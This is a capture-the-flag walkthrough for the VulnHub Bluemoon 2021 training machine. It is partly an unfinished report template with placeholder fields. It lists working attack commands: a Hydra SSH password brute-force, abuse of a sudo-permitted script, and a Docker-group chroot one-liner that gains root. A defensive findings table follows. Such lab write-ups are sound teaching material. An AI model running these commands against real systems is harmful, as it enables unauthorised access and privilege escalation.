# Bluemoon 2021 -- System Hacking Lab

## 1. Project Overview

This repository documents the completion of the **Bluemoon 2021**
vulnerable-machine practical from VulnHub. The assessment was performed
in an isolated VirtualBox environment using Kali Linux as the attacker
machine.

The objective was to perform reconnaissance, enumerate exposed services,
identify information disclosure and weak credentials, obtain an initial
foothold, escalate privileges, and reach the root account.

**Machine:** Bluemoon 2021\
**Platform:** VulnHub\
**Attacker:** Kali Linux\
**Virtualisation:** Oracle VirtualBox\
**Network:** Host-only Adapter (`192.168.56.0/24`)\
**Target IP:** Add the exact target IP used in your completed scan

> **Disclaimer:** This walkthrough documents an authorised,
> intentionally vulnerable training machine. Do not apply these
> techniques to systems without explicit permission.

## 2. Lab Environment and Network Discovery

Both Kali Linux and Bluemoon were configured to use the same VirtualBox
Host-only network.

### 2.1 Identify the Kali network interface

``` bash
ip -br -4 addr
```

### 2.2 Discover hosts on the Host-only network

``` bash
sudo netdiscover -i <interface> -r 192.168.56.0/24
```

Replace `<interface>` with the interface shown by `ip -br -4 addr`.

The discovery scan showed these addresses:

  IP address         MAC address           Notes
  ------------------ --------------------- ------------------------------
  `192.168.56.1`     `0a:00:27:00:00:08`   VirtualBox host-only network
  `192.168.56.100`   `08:00:27:72:5a:77`   Discovered virtual machine
  `192.168.56.101`   `08:00:27:62:ce:2c`   Discovered virtual machine

The target was identified by scanning the candidate virtual-machine
addresses. Record the Bluemoon IP used during the completed assessment
in the Target IP field above.

**Evidence:** Insert the host-discovery screenshot.

## 3. Scanning and Service Enumeration

After identifying the Bluemoon IP, perform a service and version scan:

``` bash
sudo nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_scan.txt
```

This scan checks all TCP ports and runs Nmap's default scripts and
service/version detection.

**Record the actual open ports and service versions from your scan
here.** Do not copy port numbers or versions from another walkthrough if
they differ from your VM.

  Port              Service       Version / Findings
  ----------------- ------------- ---------------------
  Add scan result   Add service   Add version/details

**Evidence:** Insert the Nmap output screenshot and/or include
`nmap_scan.txt`.

## 4. Web Enumeration

The web service was enumerated to identify hidden directories and files.

Example directory-enumeration command:

``` bash
dirb http://<TARGET_IP>/
```

The walkthrough path for Bluemoon includes a hidden directory named:

``` text
/hidden_text
```

Inspect the discovered page and its HTML source for information that is
not immediately visible in the browser. The page source leads to a
QR-code image:

``` text
.QR_C0d3.png
```

Download and decode the image:

``` bash
wget http://<TARGET_IP>/.QR_C0d3.png
zbarimg .QR_C0d3.png
```

The QR code provides FTP login information. Use the credentials
recovered from your own lab output; avoid publishing working credentials
if your instructor does not require them.

**Evidence to insert:** - Directory-enumeration results - `/hidden_text`
page - Page source showing the QR-code reference - QR-code decoding
result

## 5. FTP Enumeration and Credential Discovery

Connect to the FTP service using the credentials obtained from the QR
code:

``` bash
ftp <TARGET_IP>
```

After logging in, list the available files and download the relevant
files for offline inspection. The Bluemoon walkthrough path includes:

``` text
information.txt
p_lists.txt
```

Example FTP commands:

``` text
ls
get information.txt
get p_lists.txt
bye
```

Review the downloaded files:

``` bash
cat information.txt
cat p_lists.txt
```

The password list can then be used for the SSH password-auditing stage.

**Evidence to insert:** - Successful FTP login - FTP directory listing -
Downloaded files - Relevant contents of the files (redact credentials if
required)

## 6. SSH Password Auditing and Initial Access

Use Hydra with the recovered password list to audit the SSH login for
the identified account:

``` bash
hydra -l robin -P p_lists.txt ssh://<TARGET_IP>
```

If a valid password is found, connect to the machine:

``` bash
ssh robin@<TARGET_IP>
```

Confirm the account and inspect the current user's privileges:

``` bash
whoami
id
sudo -l
```

**Initial foothold:** `robin`

Record the exact Hydra result and the successful login evidence from
your own terminal output. Do not include the recovered password in a
public repository unless your instructor explicitly requires it.

**Evidence to insert:** - Hydra result showing the discovered
account/password (redact the password in public screenshots) -
Successful SSH login as `robin` - `whoami`, `id`, and `sudo -l` output

## 7. Privilege Escalation: Robin to Jerry

The `sudo -l` output reveals a permitted command involving the feedback
script:

``` text
/home/robin/project/feedback.sh
```

Inspect the script and understand how it handles user input:

``` bash
ls -l /home/robin/project/
cat /home/robin/project/feedback.sh
```

The weakness is the unsafe handling of input by a script that can be
executed with another user's privileges. In this lab, the script can be
abused to obtain a shell as `jerry`.

Document the exact command and input used in your successful run. Then
verify the new account:

``` bash
whoami
id
```

**Evidence to insert:** - `sudo -l` output - Contents/permissions of
`feedback.sh` - Successful shell as `jerry` - The intermediate flag
found under the Jerry account

## 8. Privilege Escalation: Jerry to Root

After obtaining the Jerry account, inspect group membership and
available privileges:

``` bash
id
groups
```

The lab's privilege-escalation path uses membership in the `docker`
group. Access to the Docker daemon can provide a route to the host
filesystem with root-level privileges.

The demonstrated lab command is:

``` bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Verify the resulting privilege level:

``` bash
whoami
id
```

The expected final account is:

``` text
root
```

Navigate to the root user's directory and read the final flag:

``` bash
cd /root
ls -la
cat root.txt
```

`<badge>`{=html}Root access achieved`</badge>`{=html}

**Verified root flag:**

``` text
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
```

**Evidence to insert:** - Jerry's `id`/`groups` output showing Docker
group membership - Docker command execution - `whoami` showing `root` -
`/root/root.txt` showing the verified root flag

## 9. Flags / Proof of Completion

Enter the exact values captured during your own practical:

  Level                  Flag
  ---------------------- -----------------------------------------
  User (Robin)           Add the exact flag captured in your lab
  Intermediate (Jerry)   Add the exact flag captured in your lab
  Root                   `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

The root flag above was supplied as the completed result. The other two
flag values should be copied from your own screenshots or terminal
evidence.

## 10. Findings and Security Recommendations

  -----------------------------------------------------------------------
  Finding                 Security impact         Recommendation
  ----------------------- ----------------------- -----------------------
  Sensitive information   Unauthorised users may  Do not publish
  exposed through a web   obtain service          credentials or secrets
  page/QR code            credentials             in public web content;
                                                  review exposed files
                                                  and source code

  FTP credentials and     An attacker may         Prefer secure
  files accessible on the retrieve sensitive      file-transfer
  service                 information             protocols, restrict
                                                  access, and protect
                                                  credentials

  Weak/reused password    An attacker may gain    Enforce strong unique
  discoverable through    SSH access              passwords, rate
  password auditing                               limiting, MFA where
                                                  possible, and
                                                  monitoring

  Unsafe script executed  May allow privilege     Validate input, avoid
  with another user's     escalation              unsafe command
  privileges                                      execution, and apply
                                                  least privilege

  User account has access Docker daemon access    Restrict Docker group
  to the Docker group     may allow root-level    membership to trusted
                          host access             administrators; treat
                                                  it as privileged access

  Sensitive files and     Confidentiality and     Apply restrictive file
  flags readable after    integrity of the system permissions and monitor
  privilege escalation    are compromised         privileged activity
  -----------------------------------------------------------------------

## 11. Conclusion

The Bluemoon 2021 practical was completed in an isolated VirtualBox lab.
The assessment followed a sequence of network discovery, port and
service enumeration, web and FTP enumeration, credential discovery, SSH
access, and two privilege-escalation stages.

The final stage used the Docker group misconfiguration to obtain root
access. The root flag was successfully retrieved:

`Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

This practical demonstrates why exposed credentials, weak passwords,
unsafe privileged scripts, and excessive Docker permissions can create a
path from an ordinary user account to full system compromise.
